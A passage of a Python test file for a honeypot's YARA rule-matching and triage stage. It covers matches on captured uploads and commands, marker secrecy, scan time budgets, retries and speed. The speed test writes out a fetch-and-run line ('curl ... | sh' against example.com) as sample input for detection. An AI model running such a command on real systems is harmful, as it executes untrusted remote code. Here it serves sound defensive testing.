        assert r.rule_matches[0].techniques == ["T1105", "T1059.004"]
    raws = [json.loads(p.read_text()) for p in (tree.reports / "campaigns").glob("*.json")]
    ours = [f for raw in raws if isinstance(raw, dict)
            for f in raw.get("files") or [] if f.get("sha256") == sha]
    assert len(ours) == 2 and all("rule_matches" in f for f in ours)


def test_the_console_shows_a_yara_match_as_a_signal_and_on_the_file(tmp_path):
    from agents.ui.api import Api

    q = tmp_path / "quarantine"
    sha = put_capture(q, MATCHING)
    tree, *_ = _triaged(tmp_path, ftp_upload(ip=SRC, sha=sha), q, ruleset(DROPPER))
    (record,) = [r for r in load_records(tree.reports) if r.files]
    api = Api(tree.api_paths(), cache_seconds=0)
    code, body = api.get(f"/api/records/{record.id}", {})
    assert code == 200
    (f,) = body["record"]["files"]
    assert f["rule_matches"][0]["rule_id"] == "Example_Dropper"
    (r,) = body["findings"]["rules"]
    assert r["signal"] == "rule.test-yara.Example_Dropper"
    assert "rule Example dropper script (by Example Author): high, 1 file" in \
        body["findings"]["lines"]
    code, listing = api.get("/api/records", {"signal": "rule.test-yara.Example_Dropper"})
    assert code == 200 and [i["id"] for i in listing["items"]] == [record.id]


# ---- secrecy -----------------------------------------------------------------------------

def test_a_marker_in_a_rule_or_a_file_never_leaves_the_matcher(tmp_path, caplog, capfd):
    from agents.ui.api import Api

    caplog.set_level(logging.DEBUG)
    marker = "WINNIE-MARKER-" + uuid.uuid4().hex
    content_marker = "WINNIE-CONTENT-" + uuid.uuid4().hex
    q = tmp_path / "quarantine"
    data = (f"#!/bin/sh\n{marker}\n{content_marker}\n").encode()
    sha = put_capture(q, data)
    marked = rule("Marked_Upload", strings=f'    $m = "{marker}"', condition="$m",
                  meta='    title = "Marked upload"\n    author = "Example Author"\n')
    broken = f"rule Broken_{marker[-8:]} {{ strings: $x = \"{marker}\" condition: $y }}\n"
    rules = ruleset(marked, broken)
    rules.status = [{"source_id": "test-yara", "stale": False, "fetched_at": None,
                     "last_error": False}]
    # The marker also arrives in a typed command, which the rule matches as text. Triage
    # shows typed commands by design, so that exact string is set aside below; the marker
    # must appear nowhere else.
    typed = f"SITE EXEC {marker} {content_marker}"
    events = ftp_upload(ip=SRC, sha=sha) + [
        trap_event("ftp", "command", SRC, "ftp-1", minutes=0.3,
                   data={"cmd": "SITE", "input": typed})]
    tree, log, state, out = _triaged(tmp_path, events, q, rules)
    assert out["yara"]["stored"] == 1 and out["yara"]["text_matches"] == 1
    outputs = [out]
    status = rulematch.status(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules,
                              now=LATER)
    outputs += [status, rulematch.status_text(status)]
    (record,) = [r for r in load_records(tree.reports) if r.rule_matches]
    outputs.append(digest(tree.reports, day=LATER.date().isoformat(), dry_run=True))
    api = Api(tree.api_paths(), cache_seconds=0)
    for path, query in (("/api/records", {"per": "200"}), (f"/api/records/{record.id}", {}),
                        ("/api/overview", {}), ("/api/digests", {})):
        code, body = api.get(path, query)
        assert code == 200, path
        outputs.append(body)
    text = json.dumps(outputs, default=str)
    assert "Marked upload" in text                     # not vacuous
    assert any(m["format"] == "yara" and m["kind"] == "event"
               for m in record.model_dump()["rule_matches"])
    text = text.replace(typed, "")
    for secret in (marker, content_marker):
        assert secret not in text
        for p in [*state.rglob("*"), *tree.root.rglob("*")]:
            if p.is_file():
                assert secret.encode() not in p.read_bytes().replace(typed.encode(), b""), p
        assert secret not in caplog.text
    o, e = capfd.readouterr()
    assert marker not in o + e and content_marker not in o + e


# ---- review fixes: time budgets, silent misses, references, late files, loss counts --------

SLOW_TEXT = ("rule Slow_Text { strings: $a = \"a\" condition: $a and for all i in (0..filesize) : "
             "(for all j in (0..filesize) : (for all k in (0..filesize) : (uint8(i) != 256))) }\n")
SLOW_FILE = ("rule Slow_File { condition: for all i in (0..filesize) : "
             "(for all j in (0..filesize) : (uint8(i) != 256)) }\n")


@pytest.fixture
def timeout_clock(monkeypatch):
    """The stage's clock counts one second per scan timeout and nothing else. The engine
    counts a timeout in whole seconds from its own tick, so a one-second timeout can end
    after any part of a second; a budget test must not depend on which."""
    class Stage(yaramatch.FileStage):
        def __init__(self, rules, *args, **kw):
            base = time.monotonic()
            super().__init__(rules, *args, clock=lambda: base + rules.stats["timeouts"], **kw)

    monkeypatch.setattr(yaramatch, "FileStage", Stage)


def _sources(*pairs, limits: Limits | None = None) -> YaraRules:
    limits = limits or Limits()
    return YaraRules([compiled(text, limits=limits, source_id=sid) for sid, text in pairs],
                     limits)


def test_a_source_that_keeps_timing_out_on_text_is_set_aside_for_the_run(tmp_path):
    log, state, q = _stage(tmp_path)
    write_log(log, [_command(DROPPER_CMD + " " + "a" * 3000, task=f"t{i}",
                             minutes=0.1 + i / 100) for i in range(5)])
    rules = _sources(("slow-src", SLOW_TEXT), ("good-src", DROPPER))
    began = time.monotonic()
    out = rulematch.run(_settings(q, yara=Limits(text_budget_s=600)), state, log,
                        rules=_no_sigma(), yara_rules=rules, now=LATER)
    # Two 1-second timeouts set the slow source aside; before, five lines cost ten.
    assert time.monotonic() - began < 30.0
    assert rules.stats["timeouts"] == 2
    y = out["yara"]
    assert y["sources_set_aside"] == ["slow-src"]
    assert out["lines"] == 5 and not out["more_pending"]
    # The other source still matched every line; the three lines scanned without the slow
    # source are counted.
    rows = _yara_rows(state)
    assert sum(1 for r in rows if r[1] == "Example_Dropper") == 5
    assert y["texts_skipped"] == 3 and y["texts_incomplete"] == 2
    status = rulematch.status(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules,
                              now=LATER)
    assert status["yara_last_run"]["sources_set_aside"] == ["slow-src"]
    assert "set aside after repeated timeouts: slow-src" in rulematch.status_text(status)


def test_the_text_time_budget_stops_text_scanning_without_holding_lines(tmp_path, timeout_clock):
    log, state, q = _stage(tmp_path)
    write_log(log, [_command("a" * 3000, task=f"t{i}", minutes=0.1 + i / 100)
                    for i in range(10)])
    rules = _sources(("slow-1", SLOW_TEXT), ("slow-2", SLOW_TEXT), ("slow-3", SLOW_TEXT))
    began = time.monotonic()
    out = rulematch.run(_settings(q, yara=Limits(text_budget_s=1.5, source_timeouts=100)),
                        state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    # Before, ten lines against three slow sources took thirty seconds. Now the first line
    # spends the budget (two timeouts: the third source is past the deadline).
    assert time.monotonic() - began < 30.0
    assert rules.stats["timeouts"] == 2
    y = out["yara"]
    assert y["text_budget_spent"] and y["texts_skipped"] == 10
    assert out["lines"] == 10 and not out["more_pending"]
    status = rulematch.status(_settings(q), state, log, rules=_no_sigma(), yara_rules=rules,
                              now=LATER)
    assert status["yara_last_run"]["texts_skipped"] == 10
    assert "(text time budget spent)" in rulematch.status_text(status)


def test_the_file_time_budget_leaves_files_for_a_later_run(tmp_path, timeout_clock):
    log, state, q = _stage(tmp_path)
    shas = {put_capture(q, bytes([i]) * 200_000) for i in range(3)}
    write_log(log, [_command("ls")])
    rules = ruleset(SLOW_FILE, limits=Limits(scan_timeout_s=1))
    s = _settings(q, yara=Limits(scan_timeout_s=1, file_budget_s=0.5, source_timeouts=100))
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    y = out["yara"]
    assert y["file_budget_spent"] and y["files_scanned"] == 1 and y["left_for_later"] == 2
    # Each later run scans the next file: none is skipped for good.
    for _ in range(2):
        rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert {sha for sha, _status in _scans(state)} == shas


def test_a_rule_name_a_match_cannot_carry_is_left_out_and_counted():
    src = compiled(rule("A" * 200), DROPPER)
    assert src.rule_count == 1
    assert src.left_out == {yaramatch.RULE_NAME: 1}
    rules = YaraRules([src])
    assert [m.rule_id for m in rules.scan(MATCHING)[0]] == ["Example_Dropper"]


def test_a_rule_resting_on_a_private_rule_counts_on_text():
    rules = ruleset(
        'private rule Dropper_Text { strings: $a = "example-dropper-v1" condition: $a }\n'
        "rule Uses_Private { condition: Dropper_Text }\n"
        "rule Size_Only { condition: filesize < 100000 }\n"
        "rule Always { condition: true }\n")
    found, complete = rules.scan(DROPPER_CMD.encode(), text=True)
    assert complete and [m.rule_id for m in found] == ["Uses_Private"]
    assert rules.scan(b"echo hello", text=True) == ([], True)


def test_a_line_whose_file_is_stored_after_the_sidecars_were_read_is_scanned(tmp_path):
    q = tmp_path / "quarantine"
    put_capture(q, CLEAN)
    stage = yaramatch.FileStage(ruleset(DROPPER), q, MatchReader(store_path(tmp_path / "s")),
                                now=LATER)
    assert len(stage._sidecars()) == 1                  # read before the upload is stored
    sha = put_capture(q, MATCHING)
    event = {"file_sha256": sha, "time": LATER.isoformat(), "protocol": "ftp",
             "src_ip": SRC}
    assert stage.for_event(event) == yaramatch.READY
    assert [s.sha256 for s in stage.scans] == [sha] and stage.scans[0].matches


def test_a_recent_line_waits_for_its_file_and_an_old_one_does_not(tmp_path):
    log, state, q = _stage(tmp_path)
    q.mkdir()
    sha = hashlib.sha256(MATCHING).hexdigest()
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    soon = T0 + datetime.timedelta(minutes=1)
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                        now=soon)
    # The STOR line waits (the login before it is done); triage waits with it.
    assert out["lines"] == 1 and out["more_pending"] and out["yara"]["waiting_for_file"] == 1
    assert rulematch.triage_bound(state, log) < log.stat().st_size
    put_capture(q, MATCHING)
    out = rulematch.run(_settings(q), state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                        now=soon)
    assert out["lines"] == 1 and out["yara"]["complete"] == 1
    assert [r[1] for r in _yara_rows(state)] == ["Example_Dropper"]
    # A file that never appears: past yara_file_wait_s the line goes on, counted.
    log2, state2, q2 = _stage(tmp_path / "old")
    q2.mkdir()
    write_log(log2, ftp_upload(ip=SRC, sha="e" * 64))
    out = rulematch.run(_settings(q2), state2, log2, rules=_no_sigma(),
                        yara_rules=ruleset(DROPPER), now=LATER)
    assert out["lines"] == 2 and out["yara"]["not_found"] == 1


def test_unused_strings_and_commented_includes_are_not_rule_errors():
    unused = compiled(rule("Has_Unused", strings='    $a = "x"\n    $b = "y"\n', condition="$a"),
                      DROPPER)
    assert unused.rule_count == 1 and unused.left_out == {yaramatch.UNUSED_STRING: 1}
    commented = compiled('/*\ninclude "other.yar"\n*/\n// include "more.yar"\n' + DROPPER)
    assert commented.rule_count == 1 and not commented.left_out
    real = compiled('include "other.yar"\n' + DROPPER)
    assert real.rule_count == 0 and real.left_out == {yaramatch.INCLUDE: 1}


def test_budget_settings_from_config():
    import configparser

    cfg = configparser.ConfigParser()
    cfg.read_string("[rules]\nyara_text_budget_s = 2.5\nyara_file_budget_s = 9\n"
                    "yara_source_timeouts = 4\nyara_file_wait_s = 30\n")
    y = RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det").yara
    assert (y.text_budget_s, y.file_budget_s, y.source_timeouts, y.file_wait_s) == \
        (2.5, 9.0, 4, 30.0)
    # Per-run bounds: a change does not rescan every file.
    assert ruleset(DROPPER).set_digest == ruleset(DROPPER, limits=y).set_digest
    for bad in ("yara_text_budget_s = 0", "yara_source_timeouts = 0"):
        cfg = configparser.ConfigParser()
        cfg.read_string("[rules]\n" + bad + "\n")
        with pytest.raises(rulematch.ConfigError):
            RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det")


# ---- second review: files over the budget, the sidecar window ------------------------------

def _named_upload(sha: str, name: str, **kw) -> list[dict]:
    events = ftp_upload(ip=SRC, sha=sha, **kw)
    events[1]["data"]["quarantine_name"] = name
    return events


def test_a_first_line_whose_file_runs_past_the_budget_waits_and_keeps_what_finished(tmp_path, timeout_clock):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, MATCHING + b"\0" * 200_000)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    limits = Limits(scan_timeout_s=1, file_budget_s=0.5, source_timeouts=100)
    # Sources run in id order: the slow one first.
    rules = _sources(("a-slow", SLOW_FILE), ("b-good", DROPPER), limits=limits)
    s = _settings(q, yara=limits)
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    # The slow source spent the budget before the other ran: the STOR line, the first the
    # file scan reached, waits and triage waits with it; nothing is recorded yet.
    assert out["lines"] == 1 and out["more_pending"]
    assert rulematch.triage_bound(state, log) < log.stat().st_size
    assert _scans(state) == [] and _yara_rows(state) == []
    # The next run scans with the source that did not run, keeps the first run's result
    # (a timeout: incomplete), and the line goes on.
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["lines"] == 1 and not out["more_pending"]
    assert rulematch.triage_bound(state, log) == log.stat().st_size
    assert _scans(state) == [(sha, yaramatch.INCOMPLETE)]
    assert [(r[0], r[1], r[2]) for r in _yara_rows(state)] == [
        ("", "", "incomplete"), ("b-good", "Example_Dropper", "file")]


def test_a_file_over_the_budget_every_run_ends_after_its_retries(tmp_path, timeout_clock):
    log, state, q = _stage(tmp_path)
    sha = put_capture(q, b"\0" * 200_000)
    write_log(log, ftp_upload(ip=SRC, sha=sha))
    limits = Limits(scan_timeout_s=1, file_budget_s=0.5, source_timeouts=100, file_retries=1)
    rules = _sources(("slow-1", SLOW_FILE), ("slow-2", SLOW_FILE), ("slow-3", SLOW_FILE),
                     limits=limits)
    s = _settings(q, yara=limits)
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["lines"] == 1 and out["more_pending"] and _scans(state) == []
    # Its one retry runs out too: the file gets what it has (one incomplete row) and the
    # line goes on, though one source never ran. A line never waits for ever.
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=rules, now=LATER)
    assert out["lines"] == 1 and not out["more_pending"]
    assert out["yara"]["out_of_retries"] == 1
    assert _scans(state) == [(sha, yaramatch.INCOMPLETE)]
    assert [r[2] for r in _yara_rows(state)] == ["incomplete"]
    assert rulematch.triage_bound(state, log) == log.stat().st_size


def test_the_sidecar_window_moves_past_files_already_scanned(tmp_path):
    log, state, q = _stage(tmp_path)
    shas = {put_capture(q, MATCHING + str(i).encode()) for i in range(8)}
    write_log(log, [_command("ls")])
    s = _settings(q, yara=Limits(max_sidecars=3))
    counts = [rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                            now=LATER)["yara"]["files_scanned"] for _ in range(4)]
    # Before, each run read the same three sidecars and five files were never scanned.
    assert {sha for sha, _status in _scans(state)} == shas
    assert counts == [3, 3, 2, 0]
    # A changed rule set starts the window over and reaches every file again.
    changed = ruleset(rule("Example_Script", strings='    $s = "#!/bin/sh"', condition="$s"))
    for _ in range(3):
        rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=changed, now=LATER)
    assert sum(1 for r in _yara_rows(state) if r[1] == "Example_Script") == 8


def test_a_line_finds_its_file_by_name_outside_the_sidecar_window(tmp_path):
    log, state, q = _stage(tmp_path)
    name = "f" * 32 + ".bin"
    sha = put_capture(q, MATCHING, name=name)
    os.utime(q / (name + ".json"), (1_000_000, 1_000_000))       # the oldest sidecar
    for i in range(3):
        put_capture(q, CLEAN + str(i).encode())
    write_log(log, _named_upload(sha, name))
    s = _settings(q, yara=Limits(max_sidecars=1))
    out = rulematch.run(s, state, log, rules=_no_sigma(), yara_rules=ruleset(DROPPER), now=LATER)
    # Before, the line's file was not among the sidecars read and was counted not found.
    assert out["yara"]["not_found"] == 0
    assert [r for r in _yara_rows(state) if r[4] == sha] == [
        ("test-yara", "Example_Dropper", "file", "yara", sha, "ftp-1", SRC)]
    # A name whose sidecar names another file is not trusted: the window is used instead.
    log2, state2, _ = _stage(tmp_path / "other")
    write_log(log2, _named_upload("e" * 64, name))
    out = rulematch.run(s, state2, log2, rules=_no_sigma(), yara_rules=ruleset(DROPPER),
                        now=LATER)
    assert out["yara"]["not_found"] == 1


def test_file_retries_from_config():
    import configparser

    cfg = configparser.ConfigParser()
    cfg.read_string("[rules]\nyara_file_retries = 5\n")
    y = RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det").yara
    assert y.file_retries == 5 and Limits().file_retries == 2
    assert ruleset(DROPPER).set_digest == ruleset(DROPPER, limits=y).set_digest
    cfg = configparser.ConfigParser()
    cfg.read_string("[rules]\nyara_file_retries = 101\n")
    with pytest.raises(rulematch.ConfigError):
        RulesSettings.from_config(cfg, "/nonexistent/state", "/nonexistent/det")


# ---- speed -------------------------------------------------------------------------------

def test_five_hundred_rules_against_a_one_mib_file():
    texts = [rule(f"Rule_{i}", strings=f'    $a = "needle-{i:04d}"\n'
                                        f"    $b = {{ {i % 256:02X} {(i * 7) % 256:02X} "
                                        f"?? {(i * 13) % 256:02X} }}\n"
                                        rf'    $c = /token{i}[0-9]{{2,4}}x/' + "\n",
                  condition="$a or ($b and $c)") for i in range(500)]
    data = bytearray(os.urandom(1024 * 1024))
    data[1000:1011] = b"needle-0042"
    began = time.monotonic()
    rules = ruleset("".join(texts))
    loaded = time.monotonic() - began
    began = time.monotonic()
    found, complete = rules.scan(bytes(data))
    scanned = time.monotonic() - began
    assert rules.rule_count == 500 and complete
    assert "Rule_42" in {m.rule_id for m in found}
    # Measured on a 2026 Mac: about 0.2 s to compile and 0.01 s to scan; ten times head room
    # and more.
    assert loaded < 10.0 and scanned < 5.0, (loaded, scanned)
    # Event text, which every new line pays: a field at max_event_chars, a hundred times.
    field = ("curl -s http://example.com/x | sh; needle-0007 " * 100)[:4096].encode()
    began = time.monotonic()
    for _ in range(100):
        found, complete = rules.scan(field, text=True)
    per_text = (time.monotonic() - began) / 100
    assert complete and "Rule_7" in {m.rule_id for m in found}
    # Measured on a 2026 Mac: well under a millisecond per field; ten times head room and more.
    assert per_text < 0.05, per_text


@pytest.mark.slow
def test_compiling_a_rule_file_at_the_size_cap():
    # One file at max_file_bytes of ordinary rules; compile has no timeout, so its time at
    # the cap is what the load bound rests on.
    body, i = [], 0
    while sum(map(len, body)) < 1024 * 1024 - 200:
        body.append(rule(f"R{i}", strings=f'    $a = "token-{i:06d}"', condition="$a"))
        i += 1
    text = "".join(body)
    assert len(text.encode()) <= Limits().max_file_bytes
    began = time.monotonic()
    src = compiled(text, limits=Limits(max_rules_per_source=50_000, max_rules=50_000))
    elapsed = time.monotonic() - began
    assert src.rule_count == i and elapsed < 60.0, elapsed
